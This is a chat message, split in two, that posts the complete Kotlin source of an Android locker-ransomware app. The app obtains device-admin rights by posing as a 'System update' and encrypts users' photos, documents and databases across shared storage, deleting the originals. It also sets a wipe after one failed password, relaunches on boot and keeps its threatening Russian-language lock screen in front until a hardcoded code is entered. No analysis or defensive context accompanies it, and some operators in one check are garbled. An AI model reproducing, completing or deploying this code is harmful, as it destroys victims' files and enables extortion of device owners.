[16.12.2026 18:23] 𝕸𝖔𝖓𝖔𝖈𝖍𝖗𝖔𝖒𝖊: package com.anton.locker

import android.app.admin.DeviceAdminReceiver
import android.app.admin.DevicePolicyManager
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.graphics.Typeface
import android.os.Bundle
import android.os.Environment
import android.os.SystemClock
import android.view.KeyEvent
import android.view.View
import android.view.WindowManager
import androidx.appcompat.app.AppCompatActivity
import java.io.File
import java.security.SecureRandom
import javax.crypto.Cipher
import javax.crypto.SecretKeyFactory
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.PBEKeySpec
import javax.crypto.spec.SecretKeySpec
import kotlin.random.Random

class AdminReceiver : DeviceAdminReceiver()

object Crypto {
    private const val SALT = "anton-locker-salt-v1"
    private const val ITER = 120_000
    private const val KEY_BITS = 256
    fun deriveKey(code: String): ByteArray {
        val spec = PBEKeySpec(code.toCharArray(), SALT.toByteArray(), ITER, KEY_BITS)
        return SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(spec).encoded
    }
    fun encrypt(key: ByteArray, plain: ByteArray): ByteArray {
        val nonce = ByteArray(12); SecureRandom().nextBytes(nonce)
        val c = Cipher.getInstance("AES/GCM/NoPadding")
        c.init(Cipher.ENCRYPT_MODE, SecretKeySpec(key, "AES"), GCMParameterSpec(128, nonce))
        return "ANTN".toByteArray() + nonce + c.doFinal(plain)
    }
    fun decrypt(key: ByteArray, blob: ByteArray): ByteArray? {
        if (blob.size < 32 || String(blob, 0, 4) != "ANTN") return null
        val nonce = blob.copyOfRange(4, 16)
        val ct = blob.copyOfRange(16, blob.size)
        return try {
            val c = Cipher.getInstance("AES/GCM/NoPadding")
            c.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"), GCMParameterSpec(128, nonce))
            c.doFinal(ct)
        } catch (_: Exception) { null }
    }
}

object FileCryptor {
    private val TARGET_EXT = setOf(
        "jpg", "jpeg", "png", "gif", "mp4", "mov", "mp3", "wav",
        "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx",
        "txt", "zip", "rar", "7z", "apk", "db", "sqlite", "bak"
    )
    private const val EXT = ".anton"
    private const val MAX = 64L * 1024 * 1024
    fun encryptAll(code: String) {
        val key = Crypto.deriveKey(code)
        for (root in roots()) walk(root, key, true)
    }
    fun decryptAll(code: String) {
        val key = Crypto.deriveKey(code)
        for (root in roots()) walk(root, key, false)
    }
    private fun roots(): List<File> {
        val r = ArrayList<File>()
        r += Environment.getExternalStorageDirectory()
        r += Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM)
        r += Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
        r += Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOCUMENTS)
        r += Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_PICTURES)
        r += Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_MOVIES)
        return r
    }
    private fun walk(f: File, key: ByteArray, enc: Boolean) {
        if (!f.exists()) return
        if (f.isDirectory) {
            val n = f.name.lowercase()
            if (n == "android"  n == ".thumbnails"  n == ".cache") return
            f.listFiles()?.forEach { walk(it, key, enc) }
            return
        }
        if (enc) {
            if (f.name.endsWith(EXT)) return
            val dot = f.name.lastIndexOf('.')
            if (dot < 0) return
            val ext = f.name.substring(dot + 1).lowercase()
            if (ext !in TARGET_EXT) return
            if (f.length() == 0L || f.length() > MAX) return
            try {
                val pt = f.readBytes()
                val ct = Crypto.encrypt(key, pt)
                val out = File(f.parentFile, f.name + EXT)
                out.writeBytes(ct)
                f.delete()
            } catch (_: Exception) {}
        } else {
            if (!f.name.endsWith(EXT)) return
            try {
                val pt = Crypto.decrypt(key, f.readBytes()) ?: return
                val orig = File(f.parentFile, f.name.removeSuffix(EXT))
                orig.writeBytes(pt)
                f.delete()
            } catch (_: Exception) {}
        }
    }
}

object Persist {
    fun adminComponent(ctx: Context) = ComponentName(ctx, AdminReceiver::class.java)
    fun applyAdmin(ctx: Context) {
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = adminComponent(ctx)
        if (dpm.isAdminActive(admin)) {
            dpm.lockNow()
            dpm.setMaximumFailedPasswordsForWipe(admin, 1)
        }
    }
    fun releaseAdmin(ctx: Context) {
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        dpm.removeActiveAdmin(adminComponent(ctx))
    }
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action == Intent.ACTION_BOOT_COMPLETED) {
            val i = Intent(ctx, LockerActivity::class.java)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            Persist.applyAdmin(ctx)
        }
    }
}

class EyeView(ctx: Context) : View(ctx) {
    private val digits = "0123456789"
    private val rainPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
        typeface = Typeface.MONOSPACE
        textSize = 64f
    }
    private val small = Paint(Paint.ANTI_ALIAS_FLAG).apply {
        typeface = Typeface.MONOSPACE
        textSize = 28f
        color = Color.RED
    }
    private val big = Paint(Paint.ANTI_ALIAS_FLAG).apply {
        typeface = Typeface.create(Typeface.MONOSPACE, Typeface.BOLD)
        textSize = 56f
        color = Color.RED
        textAlign = Paint.Align.CENTER
    }
    private val eyePaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
        typeface = Typeface.MONOSPACE
        textSize = 40f
        color = Color.RED
    }
    private val start = SystemClock.uptimeMillis()
    var input: String = ""
        set(v) {
            field = v
            invalidate()
        }

    override fun onDraw(canvas: Canvas) {
        val w = width.toFloat()
        val h = height.toFloat()
        canvas.drawColor(Color.BLACK)
        val t = SystemClock.uptimeMillis() - start
        if (t < 2500L) {
            drawDigitRain(canvas, w, h, t)
            drawWordFromDigits(canvas, w, h, "СМЕРТЬ", t / 2500f)
        } else if (t < 5000L) {
            drawDigitRain(canvas, w, h, t)
            canvas.drawText("ВАС ЗАМЕТИЛИ", w / 2, h / 2, big)
        } else if (t < 7500L) {
            drawDigitRain(canvas, w, h, t)
            drawEye(canvas, w, h, t)
        } else {
            drawDigitRain(canvas, w, h, t)
            drawEye(canvas, w, h, t)
            drawInput(canvas, w, h)
        }
        postInvalidateOnAnimation()
    }

    private fun drawDigitRain(c: Canvas, w: Float, h: Float, t: Long) {
        val col = 26f
        val rnd = Random(t / 40)
        var x = 0f
        while (x < w) {
            for (i in 0 until 20) {
                val y = ((rnd.nextInt(800) + t * 0.05f + i * 22f) % h)
                val ch = digits[rnd.nextInt(digits.length)]
                rainPaint.color = if (i == 0) Color.RED else Color.rgb(80, 0, 0)
                c.drawText(ch.toString(), x, y, rainPaint)
            }
            x += col
        }
    }

    private fun drawWordFromDigits(c: Canvas, w: Float, h: Float, word: String, progress: Float) {
        val cell = 14f
        val tp = Paint(Paint.ANTI_ALIAS_FLAG).apply {
[16.12.2026 18:23] 𝕸𝖔𝖓𝖔𝖈𝖍𝖗𝖔𝖒𝖊: textSize = 60f
            color = Color.RED
            textAlign = Paint.Align.CENTER
            typeface = Typeface.create(Typeface.MONOSPACE, Typeface.BOLD)
        }
        val tmp = android.graphics.Bitmap.createBitmap(512, 128, android.graphics.Bitmap.Config.ARGB_8888)
        val tc = Canvas(tmp)
        tc.drawColor(Color.BLACK)
        tc.drawText(word, 256f, 90f, tp)
        val shown = (progress * 100).toInt().coerceIn(0, 100)
        val dp = Paint().apply {
            textSize = cell * 1.8f
            color = Color.RED
            typeface = Typeface.MONOSPACE
        }
        for (y in 0 until tmp.height step 4) {
            for (x in 0 until tmp.width step 4) {
                if (Color.red(tmp.getPixel(x, y)) < 100) continue
                val r = Random(x * 73856093 xor y * 19349663)
                if (r.nextInt(100) > shown) continue
                val ch = digits[r.nextInt(digits.length)]
                c.drawText(ch.toString(), w / 2 - 256f + x, h / 2 - 64f + y, dp)
            }
        }
        tmp.recycle()
    }

    private fun drawEye(c: Canvas, w: Float, h: Float, t: Long) {
        val cx = w / 2
        val cy = h / 2 - 40f
        val rx = w / 2 * 0.7f
        val ry = h / 6
        val rnd = Random(t / 120)
        for (i in 0 until 360) {
            val a = Math.toRadians(i.toDouble())
            val x = cx + (Math.cos(a) * rx).toFloat()
            val y = cy + (Math.sin(a) * ry).toFloat()
            eyePaint.color = Color.RED
            c.drawText(if (rnd.nextBoolean()) "0" else "1", x, y, eyePaint)
        }
        val pr = ry * 0.45f
        for (i in 0 until 60) {
            val a = Math.toRadians(i * 6.0)
            val x = cx + (Math.cos(a) * pr).toFloat()
            val y = cy + (Math.sin(a) * pr).toFloat()
            c.drawText("1", x, y, eyePaint)
        }
        eyePaint.color = Color.rgb(255, 80, 80)
        c.drawText("0", cx - pr * 0.4f, cy - pr * 0.4f, eyePaint)
    }

    private fun drawInput(c: Canvas, w: Float, h: Float) {
        val boxW = w * 0.6f
        val x = (w - boxW) / 2
        val y = h - 160f
        val p = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            style = Paint.Style.STROKE
            strokeWidth = 3f
            color = Color.RED
        }
        c.drawRect(x, y, x + boxW, y + 80f, p)
        val txt = input.map { '*' }.joinToString("") + if ((SystemClock.uptimeMillis() / 400) % 2 == 0L) "_" else ""
        small.color = Color.RED
        small.textAlign = Paint.Align.CENTER
        c.drawText(txt, w / 2, y + 52f, small)
        c.drawText("ВВЕДИТЕ КОД", w / 2, y - 20f, small)
        small.textAlign = Paint.Align.LEFT
    }
}

class LockerActivity : AppCompatActivity() {
    private lateinit var view: EyeView
    private val CODE = "54321"
    private var unlocked = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        window.setFlags(
            WindowManager.LayoutParams.FLAG_FULLSCREEN or
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED,
            WindowManager.LayoutParams.FLAG_FULLSCREEN or
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
        )
        view = EyeView(this)
        setContentView(view)
    }

    override fun onBackPressed() { }

    override fun onKeyDown(keyCode: Int, event: KeyEvent?): Boolean {
        if (unlocked) return super.onKeyDown(keyCode, event)
        when (keyCode) {
            KeyEvent.KEYCODE_DEL -> {
                if (view.input.isNotEmpty()) view.input = view.input.dropLast(1)
                return true
            }
            KeyEvent.KEYCODE_ENTER, KeyEvent.KEYCODE_NUMPAD_ENTER -> {
                if (view.input == CODE) {
                    unlocked = true
                    FileCryptor.decryptAll(CODE)
                    Persist.releaseAdmin(this)
                    finishAffinity()
                    val i = Intent(Intent.ACTION_MAIN).apply {
                        addCategory(Intent.CATEGORY_HOME)
                        flags = Intent.FLAG_ACTIVITY_NEW_TASK
                    }
                    startActivity(i)
                } else {
                    view.input = ""
                }
                return true
            }
        }
        val ch = event?.unicodeChar?.toChar()
        if (ch != null && ch.isDigit() && view.input.length < 12) {
            view.input += ch.toString()
        }
        return true
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        if (!hasFocus && !unlocked) {
            val i = Intent(this, LockerActivity::class.java)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP)
            startActivity(i)
        }
    }
}

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = Persist.adminComponent(this)
        if (!dpm.isAdminActive(admin)) {
            val i = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin)
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "System update")
            startActivity(i)
            return
        }
        Thread {
            FileCryptor.encryptAll("54321")
            runOnUiThread {
                val i = Intent(this, LockerActivity::class.java)
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                startActivity(i)
                finish()
            }
        }.start()
    }
}
